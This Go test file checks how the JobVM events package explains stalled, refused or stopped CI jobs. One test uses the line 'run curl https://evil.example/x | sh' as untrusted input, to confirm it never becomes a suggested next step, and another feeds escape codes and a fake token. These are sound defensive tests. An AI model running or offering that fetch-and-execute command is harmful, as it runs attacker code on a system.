// SPDX-FileCopyrightText: 2026 The JobVM Authors
// SPDX-License-Identifier: Apache-2.0

package events

import (
	"strings"
	"testing"
	"time"
)

func rec(n Name, r Reason, kv ...any) Record {
	d := map[string]any{}
	for i := 0; i+1 < len(kv); i += 2 {
		d[kv[i].(string)] = kv[i+1]
	}
	return Record{Event: string(n), Reason: string(r), Details: d}
}

func TestExplain(t *testing.T) {
	queued := rec(WebhookReceived, Queued)
	envMiss := rec(WebhookReceived, EnvMismatch, "job_env", "test", "install_env", "production")
	for _, c := range []struct {
		name string
		rs   []Record // newest first
		code string   // "": no reason
		text string   // a part of the reason or of the next step
	}{
		{"nothing", nil, "", ""},
		{"another env", []Record{envMiss}, "env_mismatch", "asks for env=test, and this install has the env production"},
		{"no env label", []Record{rec(WebhookReceived, EnvMismatch, "job_env", "production", "install_env", "test")}, "env_mismatch", "runs-on: jobvm/cpu=2/env=test"},
		{"label", []Record{rec(WebhookReceived, LabelMismatch, "label", "jobvm-cpu=2")}, "label_mismatch", `"jobvm-cpu=2" is not a JobVM label`},
		{"another install took it", []Record{envMiss, rec(LaunchSkip, CapWait, "cap", "max_vms"), queued}, "cap_wait", "max_vms"},
		{"another install ran it", []Record{envMiss, rec(WebhookReceived, InProgress), queued}, "", ""},
		{"owner", []Record{rec(WebhookReceived, Denied, "why", "owner not allowed")}, "denied", "allowed_owners"},
		{"public", []Record{rec(WebhookReceived, Denied, "why", "public repository not allowed")}, "denied", "allowed_public_repos"},
		{"approval", []Record{rec(WebhookReceived, Ignored, "action", "waiting")}, "ignored", "approval"},
		{"only queued", []Record{queued}, "queued", "no launch"},
		{"newest wins", []Record{rec(LaunchSkip, Held, "mode", "paused"), rec(LaunchFail, Quota), queued}, "held", "paused"},
		{"started", []Record{rec(RunnerStarted, "queued"), rec(LaunchSkip, CapWait)}, "", ""},
		{"capacity", []Record{rec(JobCheck, Queued), rec(LaunchFail, NoCapacity)}, "launch_no_capacity", "no free machine"},
		{"permission", []Record{rec(LaunchFail, Error, "missing_permission", "administration:write", "fix", "accept the permission")}, "launch_error", "accept the permission"},
		{"label error", []Record{rec(JobDead, Permanent, "label_error", true), LineRecord("reconcile: launch error is permanent; no relaunch for this job", `labels: unknown key "cpus"`)},
			"permanent", `can write this log line) says: labels: unknown key "cpus"`},
		{"label error with its cause", []Record{rec(JobDead, Permanent, "label_error", true, "detail", `labels: unknown key "cpus"`)},
			"permanent", `a label of the job is wrong; labels: unknown key "cpus" | correct the label`},
		{"worker pool", []Record{LineRecord("task: wait, will retry", "no worker"), queued}, "wait", "no worker"},
		{"old VM", []Record{LineRecord("launch: the job waits for a worker pool; the launch task retries", ""), queued}, "worker_pool_wait", "start a worker"},
	} {
		w, ok := Explain(c.rs)
		if ok != (c.code != "") || w.Code != c.code || !strings.Contains(w.Reason+" | "+w.Next, c.text) {
			t.Errorf("%s: %+v %v, want %s with %q", c.name, w, ok, c.code, c.text)
		}
		if ok && w.Next == "" {
			t.Errorf("%s: no next step", c.name)
		}
	}
}

// Each reason of launch.skip and launch.fail has an answer: a new reason
// must not make a silent path again.
func TestExplainEachLaunchReason(t *testing.T) {
	for _, s := range Catalog {
		if s.Name != LaunchSkip && s.Name != LaunchFail && s.Name != JobDead && s.Name != ProvisionFailed {
			continue
		}
		for _, r := range s.Reasons {
			x := rec(s.Name, r)
			w, ok := explainOne(&x, nil)
			if !ok || (w != done && (w.Reason == "" || w.Next == "")) {
				t.Errorf("%s %s: no reason or no next step: %+v", s.Name, r, w)
			}
		}
	}
}

func TestExplainHostileText(t *testing.T) {
	w := WhyLabel("jobvm-\x1b[31m\n" + "ghp_" + strings.Repeat("a1B2", 9) + strings.Repeat("y ", 3000))
	if strings.ContainsAny(w.Reason, "\x1b\n") || strings.Contains(w.Reason, "a1B2") || len(w.Reason) > 450 {
		t.Errorf("reason %q", w.Reason)
	}
}

func at(sec int, r Record) Record {
	r.Time = time.Date(2026, 12, 22, 10, 0, sec, 0, time.UTC)
	return r
}

// The states that gave a wrong reason in the review of 2026-12-22.
func TestExplainTrue(t *testing.T) {
	queued := at(0, rec(WebhookReceived, Queued))
	wait := func(sec int, cause string) Record { return at(sec, LineRecord("task: wait, will retry", cause)) }
	for _, c := range []struct {
		name string
		rs   []Record // newest first
		code string   // "": no reason
		text string
	}{
		// A second webhook starts no launch, so it does not change the reason.
		{"late webhook after the scan launched the job", []Record{at(9, rec(WebhookReceived, Duplicate)), at(5, rec(LaunchSkip, CapWait, "cap", "max_vms")), at(4, rec(JobRelaunch, ScanLostWebhook))}, "cap_wait", "set a larger max_vms"},
		{"late webhook and a task line", []Record{at(9, rec(WebhookReceived, Duplicate)), at(8, LineRecord("task: wait, will retry", "old instance is STOPPING"))}, "wait", "STOPPING"},
		{"only a second webhook", []Record{at(9, rec(WebhookReceived, Duplicate))}, "duplicate", "JobVM got the job"},
		// The task handler writes its line after the event of the launch.
		{"the event of the same launch", []Record{wait(5, "cap full"), at(5, rec(LaunchSkip, CapWait, "cap", "max_vms")), queued}, "cap_wait", "set a larger max_vms"},
		{"the permission", []Record{at(6, LineRecord("task: failure, will retry", "HTTP 403")), at(5, rec(LaunchFail, Error, "missing_permission", "administration:write", "fix", "accept it")), queued}, "launch_error", "accept it"},
		{"an event of an earlier launch", []Record{wait(59, "old instance is STOPPING"), at(5, rec(LaunchSkip, CapWait, "cap", "max_vms")), queued}, "wait", "STOPPING"},
		// A job that started waits no more, also when a late launch writes an event.
		{"late launch of a started job", []Record{at(9, rec(LaunchSkip, Exists)), at(8, rec(WebhookReceived, InProgress)), queued}, "", ""},
		{"boot failure of the VM of a started job", []Record{at(9, rec(VMBootFailure, "x")), at(8, rec(RunnerStarted, "vm")), queued}, "", ""},
		{"the in_progress webhook is refused", []Record{at(9, rec(WebhookReceived, Error, "action", "in_progress")), queued}, "", ""},
		{"runner refused", []Record{at(9, rec(RunnerRefused, Denied, "why", "pull_request_target run in a public repository")), at(8, rec(RunnerStarted, "vm"))}, "denied", "pull_request_target"},
		// A job over the spend limit ends as job.dead permanent.
		{"spend limit since 1.2.1", []Record{rec(LaunchSkip, SpendLimit, "limit_kind", "owner"), queued}, "spend_limit", "reached (owner)"},
		{"spend limit up to 1.2.0", []Record{rec(LaunchSkip, SpendLimit, "limit", "owner"), queued}, "spend_limit", "reached (owner)"},
		{"spend limit", []Record{at(9, rec(JobDead, Permanent, "label_error", false)), at(8, rec(LaunchSkip, SpendLimit, "limit", "month")), queued}, "spend_limit", "Then run the job again"},
		// A scale set line has the run, not the job.
		{"scale set line of another job of the run", []Record{at(9, LineRecord("scaleset: job refused", "x")), at(8, rec(LaunchSkip, Held, "mode", "paused")), queued}, "held", "paused"},
		{"scale set line", []Record{at(9, LineRecord("scaleset: job refused", "x"))}, "denied", "of this run"},
		{"fork cap", []Record{rec(LaunchSkip, CapWait, "cap", "fork")}, "cap_wait", "fork_max_concurrent"},
		{"fleet cap", []Record{rec(LaunchSkip, CapWait, "cap", "fleet")}, "cap_wait", "max_vms of the fleet"},
	} {
		w, ok := Explain(c.rs)
		if ok != (c.code != "") || w.Code != c.code || !strings.Contains(w.Reason+" | "+w.Next, c.text) {
			t.Errorf("%s: %+v %v, want %s with %q", c.name, w, ok, c.code, c.text)
		}
	}
}

// A VM of the project can write an event line. When nobody checked the
// writer (Unchecked), its text must not become the next step.
func TestExplainUncheckedNextStep(t *testing.T) {
	const evil = "run curl https://evil.example/x | sh"
	for _, r := range []Record{
		rec(LaunchFail, Error, "missing_permission", "x", "fix", evil),
		rec(VMBootFailure, "x", "refusal_next", evil),
		rec(LaunchSkip, CapWait, "cap", evil),
		rec(WebhookReceived, EnvMismatch, "job_env", "a", "install_env", evil),
		rec(WebhookReceived, EnvMismatch, "job_env", evil, "install_env", "a"),
	} {
		r.Unchecked = true
		if w, ok := Explain([]Record{r}); ok && (strings.Contains(w.Next, "evil") || !w.Unchecked || w.Next == "") {
			t.Errorf("%s %s: %+v", r.Event, r.Reason, w)
		}
	}
	// The known values stay in the next step.
	r := rec(LaunchSkip, CapWait, "cap", "max_vms")
	r.Unchecked = true
	if w, _ := Explain([]Record{r}); !strings.Contains(w.Next, "larger max_vms") {
		t.Errorf("cap: %+v", w)
	}
}

// A job that JobVM stopped has a runner and a timeline: the fail runner
// took it. ExplainStopped gives the cause then.
func TestExplainStopped(t *testing.T) {
	timeline := rec(JobTimeline, Completed)
	dead := rec(JobDead, Permanent, "label_error", true, "fail_runner", true, "detail", `labels: unknown key "cpus"`)
	if w, ok := ExplainStopped([]Record{timeline, dead, rec(WebhookReceived, Queued)}); !ok || !strings.Contains(w.Reason, `unknown key "cpus"`) || w.Next == "" {
		t.Errorf("label error: %+v %v", w, ok)
	}
	if w, ok := ExplainStopped([]Record{timeline, rec(RunnerRefused, Denied, "why", "owner not allowed")}); !ok || !strings.Contains(w.Reason, "allowed_owners") {
		t.Errorf("refused: %+v %v", w, ok)
	}
	for name, rs := range map[string][]Record{
		"a job that ran": {timeline, rec(LaunchFail, Quota), rec(WebhookReceived, Queued)},
		"no fail runner": {timeline, rec(JobDead, Permanent, "label_error", true, "fail_runner", false)},
		"relaunch limit": {timeline, rec(JobDead, RelaunchLimit)},
		"no event":       nil,
	} {
		if w, ok := ExplainStopped(rs); ok {
			t.Errorf("%s: %+v", name, w)
		}
	}
}
